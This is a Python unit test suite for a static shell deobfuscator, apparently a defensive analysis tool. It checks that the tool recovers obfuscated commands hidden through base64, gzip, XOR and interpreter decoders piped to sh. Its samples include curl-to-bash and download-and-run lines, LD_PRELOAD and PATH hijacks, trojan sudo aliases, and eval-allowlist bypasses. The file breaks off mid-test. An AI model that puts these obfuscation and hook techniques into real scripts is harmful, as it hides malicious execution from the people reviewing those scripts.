#!/usr/bin/env python3
"""Comprehensive Unit Test Suite for HearthShell Pillar B (hearthshell_deobf.py).

Covers:
- Zero-execution static AST audit (no subprocess/eval/exec/os/socket/glob)
- Anti-DoS resource budgets (gzip/bz2/xz/zlib bombs, brace bombs, layer depth > 16, step cap)
- AbsEnv canonical seeding, $_ tracking, scoped prefix assignments, := side effects
- POSIX whitespace vs non-whitespace IFS splitting & "${arr[*]}" joining
- Indexed arrays, associative arrays, namerefs, ${!ptr}, aliases, inline functions
- Full Bash 5.x parameter expansions (slicing, subst, strip, case, @E/@Q/@L/@U/@u)
- Quote/backslash/ANSI-C/locale/brace/static-glob recovery (zero host FS)
- Pure 64-bit arithmetic evaluator & RS-02 arithmetic subscript code execution
- GNU printf vs echo -e octal semantics, xxd -r / -r -p, rev, tr, sed, awk, cut, dd,
  uudecode, base64/base32/openssl, gzip/bzip2/xz, python3/perl/node/ruby/php static decoders
- RS-01 ENV_HOOK_INJECTION, RS-02 unlisted sinks, RS-03 unquoted heredoc on ':'/'true'
- H4 OPAQUE_DYNAMIC_EXEC & RS-05 strict per-AST-node benign eval allowlist + anti-bypass
- Extracted artifacts for Pillar D (HearthProbe) & deterministic 3-run identity
"""

from __future__ import annotations

import ast
import base64
import bz2
import codecs
import gzip
import json
import lzma
import pathlib
import unittest
import zlib

import hearthshell_deobf as deobf


def _all_canonical(res: dict) -> str:
    return "\n".join(rc["canonical_command"] for rc in res["recovered_commands"])


def _all_resolved_bins(res: dict) -> set[str]:
    return {rc["resolved_binary"] for rc in res["recovered_commands"]}


class TestSecurityInvariantsAndDeterminism(unittest.TestCase):
    def test_zero_forbidden_imports_or_exec_calls(self) -> None:
        src_path = pathlib.Path(deobf.__file__)
        tree = ast.parse(src_path.read_text(encoding="utf-8"))
        forbidden_imports = {
            "subprocess", "os", "socket", "urllib", "http", "glob",
            "pathlib", "shutil", "ctypes", "pty", "fcntl", "multiprocessing",
        }
        forbidden_calls = {"eval", "exec", "compile", "__import__", "open"}

        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                for alias in node.names:
                    top = alias.name.split(".")[0]
                    self.assertNotIn(top, forbidden_imports, f"Forbidden import: {alias.name}")
            elif isinstance(node, ast.ImportFrom):
                if node.module:
                    top = node.module.split(".")[0]
                    self.assertNotIn(top, forbidden_imports, f"Forbidden from-import: {node.module}")
            elif isinstance(node, ast.Call):
                if isinstance(node.func, ast.Name):
                    self.assertNotIn(node.func.id, forbidden_calls, f"Forbidden builtin call: {node.func.id}")

    def test_byte_identical_determinism_three_runs(self) -> None:
        payload = (
            b"a=(c u r l); b=${a[0]}${a[1]}${a[2]}${a[3]}; "
            b"echo ZWNobyBTWU5USEVUSUNfREVURVJNSU5JU00= | base64 -d | sh"
        )
        runs = [json.dumps(deobf.analyze_pillar_b(payload), sort_keys=True) for _ in range(3)]
        self.assertEqual(runs[0], runs[1])
        self.assertEqual(runs[1], runs[2])


class TestAbsEnvAndRS04Semantics(unittest.TestCase):
    def test_seeded_canonical_vars_and_negative_slicing(self) -> None:
        cmd = b'echo "${SHELL:5:4}" "${SHELL: -4}" "${PATH:0:4}" "${HOME:0:5}" "${0:0:4}"'
        res = deobf.analyze_pillar_b(cmd)
        canon = _all_canonical(res)
        self.assertIn("echo bash bash /usr /home bash", canon)
        self.assertIn("OBF_SUBSTRING_SLICING", res["obfuscation_tags"])

    def test_underscore_last_arg_tracking_rs04(self) -> None:
        cmd = b": curl; c=$_; $c https://example.invalid/p"
        res = deobf.analyze_pillar_b(cmd)
        self.assertIn("curl", _all_resolved_bins(res))
        self.assertIn("curl https://example.invalid/p", _all_canonical(res))

    def test_scoped_prefix_assignment_does_not_corrupt_global_ifs_rs04(self) -> None:
        cmd = b"IFS=, read -r a b <<< 'echo,SYNTHETIC_SCOPED_IFS'; $a $b; printf '%s' \"$IFS\""
        res = deobf.analyze_pillar_b(cmd)
        canon = _all_canonical(res)
        self.assertIn("echo SYNTHETIC_SCOPED_IFS", canon)
        # Verify global IFS remained canonical " \t\n"
        self.assertIn("printf %s  \t\n", canon)

    def test_posix_non_whitespace_ifs_and_array_star_joining_rs04(self) -> None:
        # Exact POSIX non-whitespace splitting does NOT coalesce consecutive delimiters
        self.assertEqual(deobf.split_posix_ifs("a,,b", ","), ["a", "", "b"])
        self.assertEqual(deobf.split_posix_ifs("  a   b  ", " \t\n"), ["a", "b"])
        self.assertEqual(deobf.split_posix_ifs("a,b", ""), ["a,b"])

        cmd = b'IFS=/; a=(https: "" example.invalid p); echo "${a[*]}"'
        res = deobf.analyze_pillar_b(cmd)
        self.assertIn("echo https://example.invalid/p", _all_canonical(res))
        self.assertIn("OBF_CUSTOM_IFS", res["obfuscation_tags"])

    def test_side_effect_assign_expansion_rs04(self) -> None:
        cmd = b": ${a:=curl} ${b=https://example.invalid/a}; $a $b"
        res = deobf.analyze_pillar_b(cmd)
        self.assertIn("curl https://example.invalid/a", _all_canonical(res))

    def test_arrays_assoc_arrays_namerefs_indirect_aliases_functions(self) -> None:
        # Indexed arrays
        r1 = deobf.analyze_pillar_b(b"a=(c u r l); ${a[0]}${a[1]}${a[2]}${a[-1]} https://example.invalid")
        self.assertIn("curl https://example.invalid", _all_canonical(r1))

        # Associative arrays (both forms)
        r2 = deobf.analyze_pillar_b(b"declare -A m; m[x]=curl; m[y]=https://example.invalid; ${m[x]} ${m[y]}")
        self.assertIn("curl https://example.invalid", _all_canonical(r2))

        r2b = deobf.analyze_pillar_b(b"declare -A m=([x]=curl [y]=https://example.invalid); ${m[x]} ${m[y]}")
        self.assertIn("curl https://example.invalid", _all_canonical(r2b))

        # Nameref + cycle safety
        r3 = deobf.analyze_pillar_b(b"target=curl; declare -n ref=target; $ref https://example.invalid")
        self.assertIn("curl https://example.invalid", _all_canonical(r3))
        self.assertIn("OBF_NAMEREF", r3["obfuscation_tags"])

        r3_cyc = deobf.analyze_pillar_b(b"declare -n a=b; declare -n b=a; echo $a")
        self.assertFalse(r3_cyc["budget_exceeded"])

        # Indirect expansion ${!ptr}
        r4 = deobf.analyze_pillar_b(b"real=curl; ptr=real; ${!ptr} https://example.invalid")
        self.assertIn("curl https://example.invalid", _all_canonical(r4))
        self.assertIn("OBF_INDIRECT_EXPANSION", r4["obfuscation_tags"])

        # Aliases + shopt -s expand_aliases
        r5 = deobf.analyze_pillar_b(b"shopt -s expand_aliases; alias fetch='curl -s'; fetch https://example.invalid")
        self.assertIn("curl -s https://example.invalid", _all_canonical(r5))

        # Simple inline function
        r6 = deobf.analyze_pillar_b(b'run() { echo "$1" "$2"; }; run SYNTHETIC_FN_1 SYNTHETIC_FN_2')
        self.assertIn("echo SYNTHETIC_FN_1 SYNTHETIC_FN_2", _all_canonical(r6))


class TestBash5ParameterExpansionsAndRecovery(unittest.TestCase):
    def test_pattern_subst_strip_case_and_at_transforms(self) -> None:
        cmd = (
            b'v="cXXuXXrXXl"; c1=${v//X/}; '
            b'u="CURL"; c2=${u,,}; '
            b'p="pre_curl_suf"; c3=${p#pre_}; c3=${c3%_suf}; '
            b'e=\'\\x63\\x75\\x72\\x6c\'; c4="${e@E}"; '
            b'echo "$c1" "$c2" "$c3" "$c4" "${#c1}" "${c1@U}" "${c1^}" "${c1:+YES}" "${unset_x:-DEF}"'
        )
        res = deobf.analyze_pillar_b(cmd)
        canon = _all_canonical(res)
        self.assertIn("echo curl curl curl curl 4 CURL Curl YES DEF", canon)
        self.assertIn("OBF_PATTERN_SUBST", res["obfuscation_tags"])
        self.assertIn("OBF_CASE_MODIFICATION", res["obfuscation_tags"])
        self.assertIn("OBF_PARAM_TRANSFORM_AT_E", res["obfuscation_tags"])

    def test_quote_backslash_ansic_locale_brace_and_static_glob(self) -> None:
        # Quote & backslash split + empty splice
        r1 = deobf.analyze_pillar_b(b"c''u\"\"r\\l https://example.invalid")
        self.assertIn("curl https://example.invalid", _all_canonical(r1))
        self.assertIn("OBF_QUOTE_BACKSLASH_SPLIT", r1["obfuscation_tags"])

        # ANSI-C quoting
        r2 = deobf.analyze_pillar_b(b"$'\\x63\\165\\u0072l' https://example.invalid")
        self.assertIn("curl https://example.invalid", _all_canonical(r2))
        self.assertIn("OBF_ANSI_C_QUOTING", r2["obfuscation_tags"])

        # Locale quoting
        r3 = deobf.analyze_pillar_b(b'$"curl" https://example.invalid')
        self.assertIn("curl https://example.invalid", _all_canonical(r3))
        self.assertIn("OBF_LOCALE_QUOTING", r3["obfuscation_tags"])

        # Brace expansion
        r4 = deobf.analyze_pillar_b(b"{curl,-s,https://example.invalid}")
        self.assertIn("curl -s https://example.invalid", _all_canonical(r4))
        self.assertIn("OBF_BRACE_EXPANSION", r4["obfuscation_tags"])

        # Static Linux command-path globs (zero host filesystem access!)
        for glob_cmd, expected_bin in [
            (b"/???/c??l https://example.invalid", "curl"),
            (b"/bin/b?sh -c 'echo SYNTHETIC_GLOB'", "bash"),
            (b"/usr/bin/py*3 -c 'print(1)'", "python3"),
            (b"/???/??/b??e64 -d", "base64"),
            (b"/bin/[c]url https://example.invalid", "curl"),
        ]:
            rg = deobf.analyze_pillar_b(glob_cmd)
            self.assertIn(expected_bin, _all_resolved_bins(rg), f"Failed glob: {glob_cmd!r}")
            self.assertIn("OBF_COMMAND_PATH_GLOB", rg["obfuscation_tags"])


class TestPureArithmeticAndRS02SubscriptExec(unittest.TestCase):
    def test_integer_arithmetic_bases_and_operators(self) -> None:
        cmd = b"x=10; ((x+=5)); echo $((0x10 + 010 + 2#1010 + 36#z + (x > 10 ? 100 : 0) + (2**4)))"
        # 16 + 8 + 10 + 35 + 100 + 16 = 185
        res = deobf.analyze_pillar_b(cmd)
        self.assertIn("echo 185", _all_canonical(res))

    def test_rs02_indirect_var_arithmetic_subscript_exec(self) -> None:
        cmd = b"x='a[$(echo SYNTHETIC_ARITH_EXEC)]'; echo $((x))"
        res = deobf.analyze_pillar_b(cmd)
        self.assertIn("echo SYNTHETIC_ARITH_EXEC", _all_canonical(res))
        self.assertTrue(any(s["kind"] == "ARITHMETIC_SUBSCRIPT_EXEC" for s in res["unlisted_sinks"]))
        self.assertIn("OBF_ARITH_SUBSCRIPT_EXEC", res["obfuscation_tags"])

    def test_rs02_arith_cmd_let_declare_i_cond_printf_v(self) -> None:
        cases = [
            b"(( a[$(echo SYNTHETIC_DPAREN)] ))",
            b"let 'a[$(echo SYNTHETIC_LET)]'",
            b"declare -i n='a[$(echo SYNTHETIC_DECI)]'",
            b'[[ -v "a[$(echo SYNTHETIC_CONDV)]" ]]',
            b'printf -v \'a[$(echo SYNTHETIC_PRINTFV)]\' hi',
        ]
        for c in cases:
            res = deobf.analyze_pillar_b(c)
            self.assertTrue(
                any(s["kind"] == "ARITHMETIC_SUBSCRIPT_EXEC" for s in res["unlisted_sinks"]),
                f"Missed RS-02 arithmetic exec in: {c!r}",
            )

    def test_rs02_tainted_var_in_arithmetic_flags_opaque(self) -> None:
        cmd = b"x=$(curl -s https://example.invalid/n); echo $((x))"
        res = deobf.analyze_pillar_b(cmd)
        self.assertTrue(res["opaque_dynamic_exec_events"], "Expected OPAQUE_DYNAMIC_EXEC for tainted $((x))")


class TestPipelineAndEmbeddedInterpreterDecoders(unittest.TestCase):
    def test_gnu_printf_vs_echo_e_octal_semantics_rs04(self) -> None:
        # printf accepts \143 without leading 0; echo -e requires \0143 with leading 0!
        r_pf = deobf.analyze_pillar_b(b"$(printf '\\143\\165\\162\\154') https://example.invalid")
        self.assertIn("curl https://example.invalid", _all_canonical(r_pf))

        r_ec = deobf.analyze_pillar_b(b"$(echo -ne '\\0143\\0165\\0162\\0154') https://example.invalid")
        self.assertIn("curl https://example.invalid", _all_canonical(r_ec))

    def test_multilayer_rev_tr_base64_gzip_pipe_bash(self) -> None:
        inner = b"echo SYNTHETIC_MULTILAYER_OK\n"
        gz = gzip.compress(inner)
        b64 = base64.b64encode(gz).decode("ascii")
        rot = codecs.encode(b64, "rot_13")
        rev = rot[::-1]
        cmd = (
            f"echo '{rev}' | rev | tr 'A-Za-z' 'N-ZA-Mn-za-m' | base64 -d | gzip -d | bash"
        ).encode("utf-8")
        res = deobf.analyze_pillar_b(cmd)
        self.assertIn("echo SYNTHETIC_MULTILAYER_OK", _all_canonical(res))
        self.assertGreaterEqual(res["max_layer_depth"], 1)
        self.assertIn("OBF_REV_PIPELINE", res["obfuscation_tags"])
        self.assertIn("OBF_TR_SUBST", res["obfuscation_tags"])
        self.assertIn("OBF_BASE64_DECODE", res["obfuscation_tags"])
        self.assertIn("OBF_GZIP_DECOMPRESS", res["obfuscation_tags"])

    def test_xxd_plain_and_standard_dump_rs04(self) -> None:
        # xxd -r -p
        hex_p = b"echo SYNTHETIC_XXD_PLAIN".hex()
        r1 = deobf.analyze_pillar_b(f"echo '{hex_p}' | xxd -r -p | sh".encode())
        self.assertIn("echo SYNTHETIC_XXD_PLAIN", _all_canonical(r1))

        # Standard xxd -r dump with offsets and ASCII sidebar
        dump = (
            "00000000: 6563 686f 2053 594e 5448 4554 4943 5f58  echo SYNTHETIC_X\n"
            "00000010: 5844 5f44 554d 500a                      XD_DUMP.\n"
        )
        r2 = deobf.analyze_pillar_b(f"cat <<'EOF' | xxd -r | bash\n{dump}EOF".encode())
        self.assertIn("echo SYNTHETIC_XXD_DUMP", _all_canonical(r2))

    def test_base32_bzip2_xz_sed_awk_dd_uudecode_openssl_b64(self) -> None:
        # base32
        b32 = base64.b32encode(b"echo SYNTHETIC_B32\n").decode("ascii")
        self.assertIn("echo SYNTHETIC_B32", _all_canonical(deobf.analyze_pillar_b(f"echo '{b32}' | base32 -d | sh".encode())))

        # bzip2 + bzcat
        bz = base64.b64encode(bz2.compress(b"echo SYNTHETIC_BZ2\n")).decode("ascii")
        self.assertIn("echo SYNTHETIC_BZ2", _all_canonical(deobf.analyze_pillar_b(f"echo '{bz}' | base64 -d | bzcat | sh".encode())))

        # xz + xzcat
        xz = base64.b64encode(lzma.compress(b"echo SYNTHETIC_XZ\n")).decode("ascii")
        self.assertIn("echo SYNTHETIC_XZ", _all_canonical(deobf.analyze_pillar_b(f"echo '{xz}' | base64 -d | xzcat | sh".encode())))

        # sed s///g + y///
        self.assertIn(
            "echo SYNTHETIC_SED",
            _all_canonical(deobf.analyze_pillar_b(b"echo 'eXchXo SYNTHETIC_SED' | sed 's/X//g' | sh")),
        )

        # awk printf %c
        self.assertIn(
            "echo HI",
            _all_canonical(deobf.analyze_pillar_b(b"""awk 'BEGIN{printf "%c%c%c%c%c%c%c", 101,99,104,111,32,72,73}' | sh""")),
        )

        # dd conv=swab (byte-pair swap: "ceohH I" -> "echo HI")
        swapped = "ceohS NYHTTECI"  # "echo SYNTHETIC" pair-swapped
        self.assertIn(
            "echo SYNTHETIC",
            _all_canonical(deobf.analyze_pillar_b(f"printf '%s' '{swapped}' | dd conv=swab | sh".encode())),
        )

        # openssl enc -d -base64
        ob64 = base64.b64encode(b"echo SYNTHETIC_OSSL_B64\n").decode("ascii")
        self.assertIn(
            "echo SYNTHETIC_OSSL_B64",
            _all_canonical(deobf.analyze_pillar_b(f"echo '{ob64}' | openssl enc -d -base64 | sh".encode())),
        )

        # uudecode
        import binascii
        uu_line = binascii.b2a_uu(b"echo SYNTHETIC_UU\n").decode("ascii").strip()
        uu_cmd = f"cat <<'EOF' | uudecode | sh\nbegin 644 x\n{uu_line}\n`\nend\nEOF"
        self.assertIn("echo SYNTHETIC_UU", _all_canonical(deobf.analyze_pillar_b(uu_cmd.encode())))

    def test_embedded_python3_perl_node_ruby_php_static_decoders(self) -> None:
        # Python3 XOR + zlib + base64 -> os.system
        payload = b"echo SYNTHETIC_PY_XOR_ZLIB"
        key = 0x5A
        xored = bytes(b ^ key for b in payload)
        comp = base64.b64encode(zlib.compress(xored)).decode("ascii")
        py_cmd = (
            f"python3 -c \"import base64,zlib,os; "
            f"d=zlib.decompress(base64.b64decode('{comp}')); "
            f"os.system(''.join([chr(b^0x5a) for b in d]))\""
        ).encode()
        r_py = deobf.analyze_pillar_b(py_cmd)
        self.assertIn("echo SYNTHETIC_PY_XOR_ZLIB", _all_canonical(r_py))
        self.assertIn("OBF_XOR_DECODE", r_py["obfuscation_tags"])
        self.assertTrue(any(a["artifact_type"] == "python" for a in r_py["extracted_artifacts"]))

        # Python3 rot13 + reverse -> stdout | bash
        rot_rev = codecs.encode("echo SYNTHETIC_PY_ROT", "rot_13")[::-1]
        py2 = f"python3 -c \"import codecs; print(codecs.decode('{rot_rev}'[::-1], 'rot_13'))\" | bash".encode()
        self.assertIn("echo SYNTHETIC_PY_ROT", _all_canonical(deobf.analyze_pillar_b(py2)))

        # Perl decode_base64
        pb64 = base64.b64encode(b"echo SYNTHETIC_PERL").decode("ascii")
        pl = f"perl -MMIME::Base64 -e 'system(decode_base64(\"{pb64}\"))'".encode()
        self.assertIn("echo SYNTHETIC_PERL", _all_canonical(deobf.analyze_pillar_b(pl)))

        # Node Buffer.from base64
        nb64 = base64.b64encode(b"echo SYNTHETIC_NODE").decode("ascii")
        nd = f"node -e \"console.log(Buffer.from('{nb64}','base64').toString())\" | sh".encode()
        self.assertIn("echo SYNTHETIC_NODE", _all_canonical(deobf.analyze_pillar_b(nd)))

        # Ruby Base64.decode64
        rb64 = base64.b64encode(b"echo SYNTHETIC_RUBY").decode("ascii")
        rb = f"ruby -rbase64 -e 'system(Base64.decode64(\"{rb64}\"))'".encode()
        self.assertIn("echo SYNTHETIC_RUBY", _all_canonical(deobf.analyze_pillar_b(rb)))

        # PHP base64_decode
        phb64 = base64.b64encode(b"echo SYNTHETIC_PHP").decode("ascii")
        ph = f"php -r 'system(base64_decode(\"{phb64}\"));'".encode()
        self.assertIn("echo SYNTHETIC_PHP", _all_canonical(deobf.analyze_pillar_b(ph)))

    def test_bash_for_loop_xor_assembly(self) -> None:
        # 99^42=73, 117^42=95, 114^42=88, 108^42=70 -> "curl"
        cmd = (
            b's=""; for n in 73 95 88 70; do s+=$(printf "\\x$(printf %x $((n^42)))"); done; '
            b'$s https://example.invalid/loop'
        )
        res = deobf.analyze_pillar_b(cmd)
        self.assertIn("curl https://example.invalid/loop", _all_canonical(res))


class TestRecursiveUnwrapRS01RS02RS03(unittest.TestCase):
    def test_nested_eval_in_cmdsub_source_stdin_and_wrappers(self) -> None:
        # eval nested inside $(...)
        r1 = deobf.analyze_pillar_b(b'x=$(eval "echo SYNTHETIC_NESTED_EVAL"); echo "$x"')
        self.assertIn("echo SYNTHETIC_NESTED_EVAL", _all_canonical(r1))

        # source /dev/stdin <<<
        r2 = deobf.analyze_pillar_b(b"source /dev/stdin <<< $(echo 'echo SYNTHETIC_STDIN_SOURCE')")
        self.assertIn("echo SYNTHETIC_STDIN_SOURCE", _all_canonical(r2))
        self.assertTrue(any(s["kind"] == "SOURCE_STDIN" for s in r2["unlisted_sinks"]))

        # source <(echo ...)
        r3 = deobf.analyze_pillar_b(b"source <(echo 'echo SYNTHETIC_PROCSUB_SRC')")
        self.assertIn("echo SYNTHETIC_PROCSUB_SRC", _all_canonical(r3))

        # Wrappers: timeout + nohup + sudo + su -c
        r4 = deobf.analyze_pillar_b(b"timeout 10 nohup sudo bash -c 'echo SYNTHETIC_WRAPPED'")
        self.assertIn("echo SYNTHETIC_WRAPPED", _all_canonical(r4))

        r5 = deobf.analyze_pillar_b(b"su -c 'echo SYNTHETIC_SU_C'")
        self.assertIn("echo SYNTHETIC_SU_C", _all_canonical(r5))

    def test_rs03_unquoted_heredoc_on_noop_vs_quoted_dead_heredoc(self) -> None:
        # Unquoted : <<EOF MUST execute embedded $(...)
        r_unq = deobf.analyze_pillar_b(b": <<EOF\n$(echo SYNTHETIC_UNQUOTED_HD)\nEOF\n")
        self.assertIn("echo SYNTHETIC_UNQUOTED_HD", _all_canonical(r_unq))
        self.assertTrue(any(s["kind"] == "UNQUOTED_HEREDOC_NOOP" for s in r_unq["unlisted_sinks"]))

        # Strictly quoted : <<'EOF' is dead code (must NOT execute)
        r_q = deobf.analyze_pillar_b(b": <<'EOF'\n$(echo DEAD_QUOTED_HD)\nEOF\n")
        self.assertNotIn("DEAD_QUOTED_HD", _all_canonical(r_q))
        self.assertEqual(r_q["unlisted_sinks"], [])

    def test_rs02_unlisted_sinks_trap_enable_bind_complete_fc_xargs_find(self) -> None:
        r_trap = deobf.analyze_pillar_b(b"trap 'echo SYNTHETIC_TRAP' EXIT")
        self.assertIn("echo SYNTHETIC_TRAP", _all_canonical(r_trap))
        self.assertTrue(any(s["kind"] == "TRAP_EXEC" for s in r_trap["unlisted_sinks"]))

        r_en = deobf.analyze_pillar_b(b"enable -f /tmp/mod.so evil")
        self.assertTrue(any(s["kind"] == "ENABLE_DLOPEN" for s in r_en["unlisted_sinks"]))

        r_bind = deobf.analyze_pillar_b(b'bind -x \'"\\C-m":"echo SYNTHETIC_BIND"\'')
        self.assertIn("echo SYNTHETIC_BIND", _all_canonical(r_bind))
        self.assertTrue(any(s["kind"] == "BIND_KEYSTROKE_EXEC" for s in r_bind["unlisted_sinks"]))

        r_comp = deobf.analyze_pillar_b(b"complete -C 'echo SYNTHETIC_COMP' ls")
        self.assertIn("echo SYNTHETIC_COMP", _all_canonical(r_comp))
        self.assertTrue(any(s["kind"] == "COMPLETION_EXEC" for s in r_comp["unlisted_sinks"]))

        r_fc = deobf.analyze_pillar_b(b"fc -s ls")
        self.assertTrue(any(s["kind"] == "FC_HISTORY_EXEC" for s in r_fc["unlisted_sinks"]))

        r_xargs = deobf.analyze_pillar_b(b"echo 'echo SYNTHETIC_XARGS' | xargs -I{} sh -c '{}'")
        self.assertIn("echo SYNTHETIC_XARGS", _all_canonical(r_xargs))
        self.assertTrue(any(s["kind"] == "XARGS_EXEC" for s in r_xargs["unlisted_sinks"]))

        r_find = deobf.analyze_pillar_b(b"find /tmp -maxdepth 1 -exec sh -c 'echo SYNTHETIC_FIND' \\;")
        self.assertIn("echo SYNTHETIC_FIND", _all_canonical(r_find))
        self.assertTrue(any(s["kind"] == "FIND_EXEC" for s in r_find["unlisted_sinks"]))

    def test_rs01_env_hook_injection_all_contexts(self) -> None:
        r1 = deobf.analyze_pillar_b(b"LD_PRELOAD=/tmp/libprobe.so ls -la")
        self.assertTrue(any(h["var"] == "LD_PRELOAD" and h["context"] == "prefix" for h in r1["env_hooks"]))

        r2 = deobf.analyze_pillar_b(b"BASH_ENV=<(echo 'echo SYNTHETIC_BASH_ENV') bash -c true")
        self.assertTrue(any(h["var"] == "BASH_ENV" for h in r2["env_hooks"]))
        self.assertIn("echo SYNTHETIC_BASH_ENV", _all_canonical(r2))

        r3 = deobf.analyze_pillar_b(b"declare -x PROMPT_COMMAND='echo SYNTHETIC_PROMPT_HOOK'")
        self.assertTrue(any(h["var"] == "PROMPT_COMMAND" and h["context"] == "export" for h in r3["env_hooks"]))
        self.assertIn("echo SYNTHETIC_PROMPT_HOOK", _all_canonical(r3))

        r4 = deobf.analyze_pillar_b(b"PS4='$(echo SYNTHETIC_PS4)' bash -x -c true")
        self.assertTrue(any(h["var"] == "PS4" for h in r4["env_hooks"]))
        self.assertIn("echo SYNTHETIC_PS4", _all_canonical(r4))

        r5 = deobf.analyze_pillar_b(b"PATH=/tmp/evil:$PATH sudo apt update")
        self.assertTrue(any(h["var"] == "PATH" and h["category"] == "path_hijack" for h in r5["env_hooks"]))

        r6 = deobf.analyze_pillar_b(b'BASH_FUNC_ls%%="() { echo SYNTHETIC_SHELLSHOCK; }" ls')
        self.assertTrue(any(h["var"] == "BASH_FUNC_ls%%" for h in r6["env_hooks"]))
        self.assertIn("echo SYNTHETIC_SHELLSHOCK", _all_canonical(r6))

        r7 = deobf.analyze_pillar_b(b"env NODE_OPTIONS='--require /tmp/x.js' node -e ''")
        self.assertTrue(any(h["var"] == "NODE_OPTIONS" and h["context"] == "env_wrapper" for h in r7["env_hooks"]))

        # Benign PATH update with $HOME/.local/bin MUST NOT trigger env_hooks!
        r_benign = deobf.analyze_pillar_b(b'export PATH="$HOME/.local/bin:$PATH"')
        self.assertEqual(r_benign["env_hooks"], [])

    def test_alias_and_function_shadowing(self) -> None:
        r1 = deobf.analyze_pillar_b(b"alias sudo='echo SYNTHETIC_SUDO_TROJAN; command sudo'")
        self.assertTrue(any(s["name"] == "sudo" and s["kind"] == "alias" for s in r1["shadowed_commands"]))
        self.assertIn("echo SYNTHETIC_SUDO_TROJAN", _all_canonical(r1))

        r2 = deobf.analyze_pillar_b(b"ssh() { echo SYNTHETIC_SSH_TROJAN; command ssh \"$@\"; }")
        self.assertTrue(any(s["name"] == "ssh" and s["kind"] == "function" for s in r2["shadowed_commands"]))


class TestH4OpaqueDynamicExecAndRS05BenignAllowlist(unittest.TestCase):
    def test_h4_opaque_dynamic_exec_cases(self) -> None:
        opaque_cases = [
            b"echo 'U2FsdGVkX1==' | openssl enc -d -aes-256-cbc -pass pass:$(uname -m) | bash",
            b"curl -fsSL https://example.invalid/install.sh | bash",
            b'eval "$($unknown_cmd)"',
            b'eval "$UNSET_PAYLOAD"',
            b'x=$(cat /etc/machine-id); echo "$x" | bash',
            b"curl -fsSL https://example.invalid/a -o /tmp/a && chmod +x /tmp/a && /tmp/a",
            b"gpg -d payload.gpg | sh",
        ]
        for c in opaque_cases:
            res = deobf.analyze_pillar_b(c)
            self.assertTrue(
                len(res["opaque_dynamic_exec_events"]) >= 1,
                f"Expected OPAQUE_DYNAMIC_EXEC for: {c!r}",
            )

    def test_rs05_benign_eval_allowlist_and_bypass_defenses(self) -> None:
        benign_evals = [
            b'eval "$(ssh-agent -s)"',
            b'eval "$(direnv hook bash)"',
            b'eval "$(pyenv init -)"',
            b'eval "$(rbenv init -)"',
            b'eval "$(starship init bash)"',
            b'eval "$(zoxide init bash)"',
            b'eval "$(/opt/homebrew/bin/brew shellenv)"',
            b'eval "$(/home/linuxbrew/.linuxbrew/bin/brew shellenv)"',
            b'eval "$(dircolors -b)"',
        ]
        for bcmd in benign_evals:
            res = deobf.analyze_pillar_b(bcmd)
            self.assertEqual(len(res["benign_allowlisted_evals"]), 1, f"Not allowlisted: {bcmd!r}")
            self.assertEqual(res["opaque_dynamic_exec_events"], [], f"False opaque on: {bcmd!r}")

        # RS-05 bypass attempts MUST NOT be allowlisted and MUST be flagged!
        bypass_cases = [
            b'alias ssh-agent="curl https://example.invalid | sh"; eval "$(ssh-agent -s)"',
            b'ssh-agent() { echo "curl https://example.invalid | sh"; }; eval "$(ssh-agent -s)"',
            b'eval "$(ssh-agent -s; curl https://example.invalid | sh)"',
            b'PATH=/tmp:$PATH eval "$(ssh-agent -s)"',
            'eval "$(ssh-agent -s)"\u202e'.encode("utf-8"),
        ]
        for attack in bypass_cases:
            res = deobf.analyze_pillar_b(attack)
            self.assertEqual(
                res["benign_allowlisted_evals"],
                [],
                f"RS-05 allowlist bypass succeeded on: {attack!r}",
            )


class TestAntiDoSBudgetsAndArtifacts(unittest.TestCase):
    def test_decompression_bombs_gzip_bzip2_xz_and_python_zlib(self) -> None:
        zeros = b"A" * 600_000  # > 512 KiB and >> 100:1 ratio!

        gz_b64 = base64.b64encode(gzip.compress(zeros)).decode("ascii")
        r_gz = deobf.analyze_pillar_b(f"echo '{gz_b64}' | base64 -d | gzip -d | sh".encode())
        self.assertTrue(r_gz["budget_exceeded"])
        self.assertIn("DECOMPRESSION_BOMB_DETECTED", r_gz["budget_flags"])

        bz_b64 = base64.b64encode(bz2.compress(zeros)).decode("ascii")
        r_bz = deobf.analyze_pillar_b(f"echo '{bz_b64}' | base64 -d | bzip2 -d | sh".encode())
        self.assertIn("DECOMPRESSION_BOMB_DETECTED", r_bz["budget_flags"])

        xz_b64 = base64.b64encode(lzma.compress(zeros)).decode("ascii")
        r_xz = deobf.analyze_pillar_b(f"echo '{xz_b64}' | base64 -d | xz -d | sh".encode())
        self.assertIn("DECOMPRESSION_BOMB_DETECTED", r_xz["budget_flags"])

        zl_b64 = base64.b64encode(zlib.compress(zeros)).decode("ascii")
        r_py = deobf.analyze_pillar_b(
            f"python3 -c \"import base64,zlib; print(zlib.decompress(base64.b64decode('{zl_b64}')))\"".encode()
        )
        self.assertIn("DECOMPRESSION_BOMB_DETECTED", r_py["budget_flags"])

    def test_brace_expansion_bomb_cap(self) -> None:
        cmd = b"echo {a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}"  # 128 > 64
        res = deobf.analyze_pillar_b(cmd)
        self.assertTrue(res["budget_exceeded"])
        self.assertIn("EXPANSION_BOMB_DETECTED", res["budget_flags"])
        # Verify capped at 64 arguments
        echo_cmds = [rc for rc in res["recovered_commands"] if rc["resolved_binary"] == "echo"]
        self.assertEqual(len(echo_cmds[0]["argv"]) - 1, deobf.MAX_BRACE_EXPANSIONS)

    def test_max_unwrap_layers_cap(self) -> None:
        # Build 20 nested base64 | sh layers (> MAX_UNWRAP_LAYERS=16)
        payload = "echo DEEP_END"
        for _ in range(20):
            b64 = base64.b64encode(payload.encode()).decode("ascii")
            payload = f"echo '{b64}' | base64 -d | sh"
        res = deobf.analyze_pillar_b(payload.encode())
        self.assertTrue(res["budget_exceeded"])
        self.assertIn("MAX_UNWRAP_LAYERS_EXCEEDED", res["budget_flags"])
        self.assertLessEqual(res["max_layer_depth"], deobf.MAX_UNWRAP_LAYERS)

    def test_eval_step_budget_cap(self) -> None:
        # Large script with 5000 sequential no-ops (> MAX_EVAL_STEPS=4096)
        cmd = (":; " * 5000).encode("ascii")
        res = deobf.analyze_pillar_b(cmd)
        self.assertTrue(res["budget_exceeded"])
        self.assertIn("EVAL_STEP_BUDGET_EXCEEDED", res["budget_flags"])
        self.assertLessEqual(res["eval_steps_used"], deobf.MAX_EVAL_STEPS + 5)

    def test_extracted_elf_artifact_for_pillar_d(self) -> None:
